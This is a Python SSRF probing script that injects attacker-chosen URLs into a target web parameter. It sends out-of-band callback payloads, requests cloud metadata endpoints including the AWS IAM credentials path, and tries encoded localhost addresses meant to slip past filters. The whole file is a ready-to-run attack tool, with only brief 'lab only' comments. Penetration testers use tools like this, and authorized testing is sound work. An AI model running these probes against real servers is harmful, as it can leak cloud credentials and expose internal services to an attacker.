#!/usr/bin/env python3
"""
SSRF probe — tests parameters for Server-Side Request Forgery.

Injects callback URLs into parameters and detects whether the server
makes outbound connections. Supports DNS-only callbacks (no HTTP server
needed), common SSRF bypass techniques, and cloud metadata endpoint probing.

Usage:
    # With interactsh callback
    python probe.py --url "http://localhost:5000/fetch?url=http://example.com" \
      --param url --callback xyz.oast.fun

    # Probe cloud metadata (AWS/GCP/Azure) — lab only
    python probe.py --url "http://localhost:5000/fetch?url=http://example.com" \
      --param url --metadata
"""

import argparse
import ipaddress
import socket
import sys
import urllib.parse

import requests
from colorama import Fore, Style, init

init(autoreset=True)

CLOUD_METADATA_ENDPOINTS = [
    # AWS
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://[::ffff:169.254.169.254]/latest/meta-data/",
    # AWS via redirect bypass
    "http://169.254.169.254.nip.io/latest/meta-data/",
    # GCP
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://169.254.169.254/computeMetadata/v1/",
    # Azure
    "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
    # Generic link-local
    "http://169.254.169.254/",
]

BYPASS_VARIANTS = [
    # Decimal IP
    "http://2130706433/",             # 127.0.0.1
    "http://0177.0.0.1/",            # octal
    "http://0x7f000001/",            # hex
    # IPv6
    "http://[::1]/",
    "http://[::ffff:127.0.0.1]/",
    # URL encoding
    "http://%31%32%37%2e%30%2e%30%2e%31/",
    # DNS rebinding placeholder
    "http://localtest.me/",
    # Double URL encode
    "http://127%252e0%252e0%252e1/",
]


def is_internal(url: str) -> bool:
    try:
        host = urllib.parse.urlparse(url).hostname
        ip = ipaddress.ip_address(socket.gethostbyname(host))
        return ip.is_private or ip.is_loopback or ip.is_link_local
    except Exception:
        return False


def test_callback(session, url: str, param: str, callback_host: str, timeout: int):
    """Inject callback URLs and report — actual callback detection requires external server."""
    callback_urls = [
        f"http://{callback_host}/ssrf-probe",
        f"https://{callback_host}/ssrf-probe",
        f"http://{callback_host}:8080/ssrf-probe",
        f"ftp://{callback_host}/ssrf-probe",
        # DNS-only
        f"http://ssrf-test.{callback_host}/",
    ]

    print(f"[*] Injecting callback payloads → {callback_host}")
    parsed = urllib.parse.urlparse(url)
    base_params = dict(urllib.parse.parse_qsl(parsed.query))
    base_url = urllib.parse.urlunparse(parsed._replace(query=""))

    for cb_url in callback_urls:
        params = dict(base_params)
        params[param] = cb_url
        try:
            resp = session.get(base_url, params=params, timeout=timeout, allow_redirects=False)
            print(f"  [{resp.status_code}] {cb_url}")
        except requests.Timeout:
            print(f"  [TIMEOUT] {cb_url}  ← possible SSRF (server hung waiting for callback)")
        except requests.RequestException as e:
            print(f"  [ERR] {cb_url}: {e}")

    print(f"\n[*] Monitor {callback_host} for incoming connections.")
    print("[*] DNS hit with no HTTP response still confirms SSRF.\n")


def test_metadata(session, url: str, param: str, timeout: int):
    print("[*] Testing cloud metadata endpoints (lab/authorized use only)")
    parsed = urllib.parse.urlparse(url)
    base_params = dict(urllib.parse.parse_qsl(parsed.query))
    base_url = urllib.parse.urlunparse(parsed._replace(query=""))

    for endpoint in CLOUD_METADATA_ENDPOINTS:
        params = dict(base_params)
        params[param] = endpoint
        try:
            resp = session.get(base_url, params=params, timeout=timeout, allow_redirects=False)
            body_preview = resp.text[:120].replace('\n', ' ')
            if resp.status_code == 200 and len(resp.content) > 10:
                print(f"{Fore.RED}[!] HIT {resp.status_code} {endpoint}")
                print(f"    Body: {body_preview}{Style.RESET_ALL}")
            else:
                print(f"  [{resp.status_code}] {endpoint}")
        except requests.Timeout:
            print(f"  [TIMEOUT] {endpoint}")
        except requests.RequestException:
            pass


def test_bypasses(session, url: str, param: str, timeout: int):
    print("[*] Testing localhost bypass techniques")
    parsed = urllib.parse.urlparse(url)
    base_params = dict(urllib.parse.parse_qsl(parsed.query))
    base_url = urllib.parse.urlunparse(parsed._replace(query=""))

    for bypass_url in BYPASS_VARIANTS:
        params = dict(base_params)
        params[param] = bypass_url
        try:
            resp = session.get(base_url, params=params, timeout=timeout, allow_redirects=False)
            if resp.status_code not in (400, 403, 422):
                print(f"{Fore.YELLOW}[?] [{resp.status_code}] {bypass_url} — worth investigating{Style.RESET_ALL}")
            else:
                print(f"  [{resp.status_code}] {bypass_url}")
        except requests.Timeout:
            print(f"  [TIMEOUT] {bypass_url}")
        except requests.RequestException:
            pass


def main():
    p = argparse.ArgumentParser(description="SSRF probe")
    p.add_argument("--url", required=True, help="Target URL with vulnerable parameter")
    p.add_argument("--param", required=True, help="Parameter to inject into")
    p.add_argument("--callback", help="Callback host for OOB detection (e.g. xyz.oast.fun)")
    p.add_argument("--metadata", action="store_true", help="Test cloud metadata endpoints")
    p.add_argument("--bypasses", action="store_true", help="Test localhost bypass techniques")
    p.add_argument("--timeout", type=int, default=8)
    args = p.parse_args()

    session = requests.Session()

    if args.callback:
        test_callback(session, args.url, args.param, args.callback, args.timeout)

    if args.metadata:
        test_metadata(session, args.url, args.param, args.timeout)

    if args.bypasses:
        test_bypasses(session, args.url, args.param, args.timeout)

    if not any([args.callback, args.metadata, args.bypasses]):
        print("Specify at least one of: --callback HOST, --metadata, --bypasses")
        p.print_help()


if __name__ == "__main__":
    main()
